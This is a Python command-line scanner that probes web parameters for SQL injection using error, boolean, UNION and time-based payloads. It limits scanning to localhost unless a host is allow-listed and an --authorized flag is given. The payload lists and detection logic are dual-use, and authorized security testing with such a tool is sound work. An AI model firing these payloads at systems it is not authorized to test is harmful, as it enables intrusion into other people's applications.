#!/usr/bin/env python3
"""
Simple SQL injection scanner - for authorized testing only.

Quick use:
    python scanner.py
    python scanner.py "http://127.0.0.1:8000/vulnerable?id=1"
    python scanner.py "http://127.0.0.1/dvwa/vulnerabilities/sqli/?id=1&Submit=Submit" ^
        --cookie "PHPSESSID=abc123; security=low"

Only localhost is allowed by default. To scan a lab host you own:
    python scanner.py "https://lab.local/app?id=1" --allow lab.local --authorized

Test techniques: error-based, boolean-based, UNION-based, time-based.
Results are printed and saved in the results/ folder.
"""

import argparse
import difflib
import ipaddress
import json
import re
import secrets
import threading
import time
import urllib.error
import urllib.parse
import urllib.request
from concurrent.futures import ThreadPoolExecutor, as_completed
from datetime import datetime
from pathlib import Path

DELAY = 3              # seconds used by time-based payloads
UNION_COLUMNS = 6      # how many UNION column counts to try
MAX_BODY = 1_000_000   # do not read huge responses

# ---------------------------------------------------------------------------
# Payloads
# ---------------------------------------------------------------------------

ERROR_SUFFIXES = ["'", '"', "')", "';", "\\"]

BOOLEAN_PAIRS = [
    ("' AND '1'='1' -- -", "' AND '1'='2' -- -"),
    ("' AND '1'='1", "' AND '1'='2"),
    ('" AND "1"="1" -- -', '" AND "1"="2" -- -'),
    (" AND 1=1 -- -", " AND 1=2 -- -"),
    (") AND 1=1 -- -", ") AND 1=2 -- -"),
]

TIME_PAYLOADS = [
    ("mysql", "' AND SLEEP({d})-- -"),
    ("mysql", " AND SLEEP({d})"),
    ("postgresql", "';SELECT pg_sleep({d})-- -"),
    ("mssql", "';WAITFOR DELAY '0:0:{d}'-- -"),
    ("oracle", "' AND 1=dbms_pipe.receive_message('x',{d})-- -"),
]

# DBMS-specific patterns first, generic last.
ERROR_PATTERNS = [
    ("mysql", re.compile(r"you have an error in your sql syntax|warning:?\s*mysql|mysql_fetch_", re.I)),
    ("mysql", re.compile(r"check the manual that corresponds to your (?:mysql|mariadb)", re.I)),
    ("postgresql", re.compile(r"syntax error at or near|unterminated quoted string|pg_query\(\)", re.I)),
    ("mssql", re.compile(r"microsoft sql server|unclosed quotation mark|incorrect syntax near|odbc sql server", re.I)),
    ("oracle", re.compile(r"ora-\d{4,5}|quoted string not properly terminated", re.I)),
    ("sqlite", re.compile(r"sqlite3?\.(?:operationalerror|databaseerror)|unrecognized token:|no such column:", re.I)),
    ("generic", re.compile(r"sql syntax.{0,30}error|sqlstate|database error|jdbc.{0,30}exception", re.I)),
]

# ---------------------------------------------------------------------------
# Small helpers
# ---------------------------------------------------------------------------


def strip_html(text):
    text = re.sub(r"<script.*?</script>", " ", text, flags=re.I | re.S)
    text = re.sub(r"<style.*?</style>", " ", text, flags=re.I | re.S)
    text = re.sub(r"<[^>]+>", " ", text)
    return re.sub(r"\s+", " ", text).strip().lower()


def similarity(a, b):
    a, b = strip_html(a)[:8000], strip_html(b)[:8000]
    if a == b:
        return 1.0
    if not a or not b:
        return 0.0
    return difflib.SequenceMatcher(None, a, b).ratio()


def median(values):
    values = sorted(values)
    if not values:
        return 0.0
    middle = len(values) // 2
    if len(values) % 2:
        return values[middle]
    return (values[middle - 1] + values[middle]) / 2


def find_sql_error(text):
    for dbms, pattern in ERROR_PATTERNS:
        match = pattern.search(text or "")
        if match:
            return dbms, match.group(0)
    return None


def is_local(host):
    if host == "localhost":
        return True
    try:
        return ipaddress.ip_address(host).is_loopback
    except ValueError:
        return False


def check_scope(url, allow, authorized):
    """Return (allowed, reason). Only loopback is allowed by default."""
    host = (urllib.parse.urlsplit(url).hostname or "").lower()
    if urllib.parse.urlsplit(url).scheme not in ("http", "https"):
        return False, "URL must start with http:// or https://"
    if not host:
        return False, "URL has no host"
    if is_local(host):
        return True, "local target"

    for item in allow:
        item = item.strip().lower()
        if host == item or (item.startswith("*.") and host.endswith(item[1:])):
            if authorized:
                return True, f"allowed by --allow {item}"
            return False, f"{host} is allow-listed but --authorized was not given"

    return False, (
        f"{host} is not a local target. This tool only scans localhost by default. "
        f"If you are authorized, use: --allow {host} --authorized"
    )


class SafeRedirects(urllib.request.HTTPRedirectHandler):
    """Block redirects that leave the authorized scope."""

    def __init__(self, allow, authorized):
        super().__init__()
        self.allow = allow
        self.authorized = authorized

    def redirect_request(self, req, fp, code, msg, headers, newurl):
        allowed, reason = check_scope(newurl, self.allow, self.authorized)
        if not allowed:
            raise RuntimeError(f"blocked redirect to {newurl}: {reason}")
        return super().redirect_request(req, fp, code, msg, headers, newurl)


class RateLimiter:
    """Space requests out evenly so we do not hammer the target."""

    def __init__(self, requests_per_second):
        self.interval = 1.0 / requests_per_second
        self.lock = threading.Lock()
        self.next_time = 0.0

    def wait(self):
        with self.lock:
            now = time.monotonic()
            sleep_for = max(0.0, self.next_time - now)
            self.next_time = max(now, self.next_time) + self.interval
        if sleep_for > 0:
            time.sleep(sleep_for)


class Fetcher:
    def __init__(self, allow, authorized, rate, cookie=None, timeout=10):
        self.timeout = timeout
        self.limiter = RateLimiter(rate)
        self.opener = urllib.request.build_opener(SafeRedirects(allow, authorized))
        self.headers = {
            "User-Agent": "simple-sqli-scanner/1.0",
            "Accept": "*/*",
        }
        if cookie:
            self.headers["Cookie"] = cookie
        self.lock = threading.Lock()
        self.requests = 0
        self.errors = 0

    def fetch(self, url, method="GET", body=None, content_type=None):
        headers = dict(self.headers)
        if content_type:
            headers["Content-Type"] = content_type

        self.limiter.wait()
        with self.lock:
            self.requests += 1

        started = time.monotonic()
        try:
            request = urllib.request.Request(
                url, data=body, headers=headers, method=method.upper()
            )
            with self.opener.open(request, timeout=self.timeout) as response:
                raw = response.read(MAX_BODY)
                text = self._decode(raw, response.headers)
                status = response.status
        except urllib.error.HTTPError as exc:
            raw = exc.read(MAX_BODY)
            text = self._decode(raw, exc.headers)
            status = exc.code
        except Exception as exc:
            with self.lock:
                self.errors += 1
            return {
                "status": 0,
                "text": "",
                "time": time.monotonic() - started,
                "error": str(exc),
            }

        return {
            "status": status,
            "text": text,
            "time": time.monotonic() - started,
            "error": None,
        }

    @staticmethod
    def _decode(raw, headers):
        charset = "utf-8"
        try:
            charset = headers.get_content_charset() or "utf-8"
        except AttributeError:
            pass
        try:
            return raw.decode(charset, errors="replace")
        except LookupError:
            return raw.decode("utf-8", errors="replace")


# ---------------------------------------------------------------------------
# Target handling
# ---------------------------------------------------------------------------


def load_target(url, post):
    parts = urllib.parse.urlsplit(url)
    if post is not None:
        params = urllib.parse.parse_qs(post, keep_blank_values=True)
        location = "form"
        method = "POST"
        body = post.encode("utf-8")
        content_type = "application/x-www-form-urlencoded"
    else:
        params = urllib.parse.parse_qs(parts.query, keep_blank_values=True)
        location = "query"
        method = "GET"
        body = None
        content_type = None

    if not params:
        raise ValueError(
            "No parameters found. Add something like ?id=1 to the URL "
            'or pass a form body with --post "name=value".'
        )

    return {
        "url": url,
        "method": method,
        "body": body,
        "content_type": content_type,
        "params": params,
        "location": location,
    }


def make_request(target, name, payload):
    params = {key: list(values) for key, values in target["params"].items()}
    params[name] = [payload]
    encoded = urllib.parse.urlencode(
        [(key, value) for key, values in params.items() for value in values]
    )

    if target["location"] == "query":
        parts = urllib.parse.urlsplit(target["url"])
        url = urllib.parse.urlunsplit(
            (parts.scheme, parts.netloc, parts.path, encoded, parts.fragment)
        )
        return url, "GET", None, None

    return (
        target["url"],
        "POST",
        encoded.encode("utf-8"),
        "application/x-www-form-urlencoded",
    )


def request_payload(fetcher, target, name, payload):
    url, method, body, content_type = make_request(target, name, payload)
    return fetcher.fetch(url, method, body, content_type)


def make_finding(target, name, kind, payload, dbms, evidence, confidence):
    return {
        "parameter": name,
        "location": target["location"],
        "type": kind,
        "dbms": dbms,
        "payload": payload,
        "evidence": evidence,
        "confidence": confidence,
    }


# ---------------------------------------------------------------------------
# Checks
# ---------------------------------------------------------------------------


def check_error(fetcher, target, name, baseline, log):
    if find_sql_error(baseline["text"]):
        log(f"  note: {name} baseline already contains a SQL error, skipping error checks")
        return []

    original = target["params"][name][0]
    for suffix in ERROR_SUFFIXES:
        payload = original + suffix
        response = request_payload(fetcher, target, name, payload)
        if response["error"]:
            continue

        match = find_sql_error(response["text"])
        if match:
            dbms, signature = match
            log(f"  [!] error-based hit on {name}")
            return [
                make_finding(
                    target, name, "Error-based", payload, dbms,
                    f"response contains SQL error: {signature}",
                    95 if dbms != "generic" else 85,
                )
            ]
    return []


def check_boolean(fetcher, target, name, baseline, log):
    original = target["params"][name][0]
    weak_hit = None

    for index, (true_suffix, false_suffix) in enumerate(BOOLEAN_PAIRS):
        if index >= 3:
            break

        true_payload = original + true_suffix
        false_payload = original + false_suffix
        true_response = request_payload(fetcher, target, name, true_payload)
        false_response = request_payload(fetcher, target, name, false_payload)

        if true_response["error"] or false_response["error"]:
            continue
        if true_response["status"] != baseline["status"]:
            continue

        true_sim = similarity(true_response["text"], baseline["text"])
        false_sim = similarity(false_response["text"], baseline["text"])
        cross_sim = similarity(true_response["text"], false_response["text"])
        delta = true_sim - max(false_sim, cross_sim)

        if true_sim < 0.90 or delta < 0.05 or false_sim > 0.985:
            continue

        evidence = (
            f"TRUE page matches baseline ({true_sim:.3f}), FALSE page differs "
            f"({false_sim:.3f}), TRUE vs FALSE similarity {cross_sim:.3f}"
        )

        # A big difference is enough. A small one must show up twice.
        if delta >= 0.10:
            log(f"  [!] boolean-based hit on {name}")
            return [make_finding(target, name, "Boolean-based", true_payload, "unknown", evidence, 90)]

        if weak_hit is not None:
            log(f"  [!] boolean-based hit on {name} (confirmed twice)")
            return [make_finding(target, name, "Boolean-based", true_payload, "unknown", evidence, 92)]

        weak_hit = (true_payload, evidence)

    return []


def check_union(fetcher, target, name, baseline, log):
    original = target["params"][name][0]
    token = "sqli" + secrets.token_hex(5)

    # If the page simply repeats whatever we type, marker reflection is useless.
    echo_test = request_payload(fetcher, target, name, token)
    if not echo_test["error"] and token in echo_test["text"]:
        log(f"  note: {name} page echoes input, skipping UNION checks")
        return []

    for columns in range(1, UNION_COLUMNS + 1):
        columns_sql = ",".join([f"'{token}'"] + ["NULL"] * (columns - 1))
        for prefix in (f"{original}' UNION SELECT ", f"{original} UNION SELECT "):
            payload = prefix + columns_sql + "-- -"
            response = request_payload(fetcher, target, name, payload)
            if response["error"]:
                continue
            if token not in response["text"]:
                continue
            if find_sql_error(response["text"]):
                continue  # marker probably came from a printed SQL error page

            log(f"  [!] UNION-based hit on {name} ({columns} columns)")
            return [
                make_finding(
                    target, name, "UNION-based", payload, "unknown",
                    f"random marker {token!r} appeared in the response "
                    f"using a {columns}-column UNION SELECT",
                    90,
                )
            ]
    return []


def check_time(fetcher, target, name, baseline_latency, log, timing_lock):
    if baseline_latency <= 0:
        return []

    original = target["params"][name][0]
    threshold = baseline_latency + DELAY * 0.75

    # Only one timing test at a time, otherwise parallel requests distort results.
    with timing_lock:
        for dbms, template in TIME_PAYLOADS:
            payload = original + template.format(d=DELAY)
            first = request_payload(fetcher, target, name, payload)
            if first["error"] or first["time"] < threshold:
                continue

            second = request_payload(fetcher, target, name, payload)
            if second["error"] or second["time"] < threshold:
                continue

            log(f"  [!] time-based hit on {name} ({dbms})")
            return [
                make_finding(
                    target, name, "Time-based", payload, dbms,
                    f"request took {first['time']:.2f}s and {second['time']:.2f}s "
                    f"with a {DELAY}s delay; baseline was {baseline_latency:.2f}s",
                    90,
                )
            ]
    return []


def scan_parameter(fetcher, target, name, baseline, baseline_latency, timing_lock, log):
    findings = []
    findings += check_error(fetcher, target, name, baseline, log)
    findings += check_boolean(fetcher, target, name, baseline, log)
    findings += check_union(fetcher, target, name, baseline, log)
    findings += check_time(fetcher, target, name, baseline_latency, log, timing_lock)
    return findings


# ---------------------------------------------------------------------------
# Output
# ---------------------------------------------------------------------------


def save_results(target, names, findings, fetcher, started_at):
    out_dir = Path("results")
    out_dir.mkdir(exist_ok=True)
    stamp = datetime.now().strftime("%Y%m%d_%H%M%S")

    data = {
        "scanned_at": datetime.now().isoformat(timespec="seconds"),
        "started_at": started_at,
        "target": target["url"],
        "method": target["method"],
        "parameters": names,
        "requests_sent": fetcher.requests,
        "request_errors": fetcher.errors,
        "findings": findings,
    }

    json_path = out_dir / f"scan_{stamp}.json"
    counter = 2
    while json_path.exists():
        json_path = out_dir / f"scan_{stamp}_{counter}.json"
        counter += 1
    log_path = json_path.with_suffix(".log")
    json_path.write_text(json.dumps(data, indent=2), encoding="utf-8")

    lines = [
        "SQL injection scan result",
        f"Target: {target['url']}",
        f"Method: {target['method']}",
        f"Started: {started_at}",
        f"Requests: {fetcher.requests}",
        f"Findings: {len(findings)}",
        "",
    ]
    for index, finding in enumerate(findings, start=1):
        lines += [
            f"[{index}] {finding['type']} - {finding['parameter']} ({finding['location']})",
            f"    confidence: {finding['confidence']}%",
            f"    dbms      : {finding['dbms']}",
            f"    payload   : {finding['payload']}",
            f"    evidence  : {finding['evidence']}",
            "",
        ]
    log_path.write_text("\n".join(lines), encoding="utf-8")
    return json_path, log_path


def print_findings(findings):
    if not findings:
        print("\nNo SQL injection indicators found.")
        print("Note: this does not guarantee the app is safe. Manual review is still useful.")
        return

    print(f"\nFound {len(findings)} issue(s):")
    for index, finding in enumerate(findings, start=1):
        print(f"\n[{index}] {finding['type']} - {finding['parameter']} ({finding['location']})")
        print(f"    confidence: {finding['confidence']}%")
        print(f"    dbms      : {finding['dbms']}")
        print(f"    payload   : {finding['payload']}")
        print(f"    evidence  : {finding['evidence']}")


# ---------------------------------------------------------------------------
# Main
# ---------------------------------------------------------------------------


def parse_args():
    parser = argparse.ArgumentParser(
        description="Simple SQL injection scanner (authorized/local targets only)."
    )
    parser.add_argument("url", nargs="?", help="target URL; you will be prompted if omitted")
    parser.add_argument("--post", help='form body, e.g. "username=admin&password=x"')
    parser.add_argument("--cookie", help='Cookie header value, e.g. "PHPSESSID=abc; security=low"')
    parser.add_argument("--workers", type=int, default=4, help="parallel parameters (default 4)")
    parser.add_argument("--rate", type=float, default=5.0, help="requests per second (default 5)")
    parser.add_argument("--timeout", type=float, default=10.0, help="request timeout in seconds")
    parser.add_argument("--allow", action="append", default=[], help="allow a lab host (repeatable)")
    parser.add_argument(
        "--authorized",
        action="store_true",
        help="confirm you have permission to test allow-listed hosts",
    )
    return parser.parse_args()


def main():
    args = parse_args()

    url = args.url
    if not url:
        url = input("Target URL: ").strip()
    if not url:
        print("[!] No URL given.")
        return 2

    allowed, reason = check_scope(url, args.allow, args.authorized)
    if not allowed:
        print(f"[BLOCKED] {reason}")
        print("Only test sites you own or have written permission to test.")
        return 2

    if args.workers < 1 or args.rate <= 0:
        print("[!] --workers must be >= 1 and --rate must be > 0")
        return 2

    try:
        target = load_target(url, args.post)
    except ValueError as exc:
        print(f"[!] {exc}")
        return 2

    names = list(target["params"])
    started_at = datetime.now().isoformat(timespec="seconds")
    fetcher = Fetcher(
        args.allow, args.authorized, args.rate,
        cookie=args.cookie, timeout=args.timeout,
    )

    print(f"Target : {target['method']} {url}")
    print(f"Input  : {', '.join(names)} ({target['location']})")
    print(f"Scope  : {reason}")
    print(f"Rate   : {args.rate:g} req/s, {args.workers} worker(s)")
    print()

    baseline_request = (target["url"], target["method"], target["body"], target["content_type"])
    baseline = fetcher.fetch(*baseline_request)
    if baseline["error"]:
        print(f"[!] Baseline request failed: {baseline['error']}")
        return 3
    print(f"Baseline: HTTP {baseline['status']}, {len(baseline['text'])} bytes")

    # A few quiet samples for time-based comparison.
    samples = [baseline["time"]]
    for _ in range(2):
        response = fetcher.fetch(*baseline_request)
        if not response["error"]:
            samples.append(response["time"])
    baseline_latency = median(samples)

    print("\nScanning parameters...")
    print_lock = threading.Lock()
    timing_lock = threading.Lock()

    def log(message):
        with print_lock:
            print(message)

    findings = []
    with ThreadPoolExecutor(max_workers=args.workers) as pool:
        jobs = {
            pool.submit(
                scan_parameter, fetcher, target, name, baseline,
                baseline_latency, timing_lock, log,
            ): name
            for name in names
        }
        for job in as_completed(jobs):
            name = jobs[job]
            try:
                found = job.result()
            except Exception as exc:
                log(f"  [error] {name}: {exc}")
                continue
            findings.extend(found)
            log(f"  [done] {name}: {len(found)} finding(s)")

    print_findings(findings)
    json_path, log_path = save_results(target, names, findings, fetcher, started_at)
    print(f"\nSaved    : {json_path}")
    print(f"Text log : {log_path}")
    print(f"Requests : {fetcher.requests} ({fetcher.errors} error(s))")
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
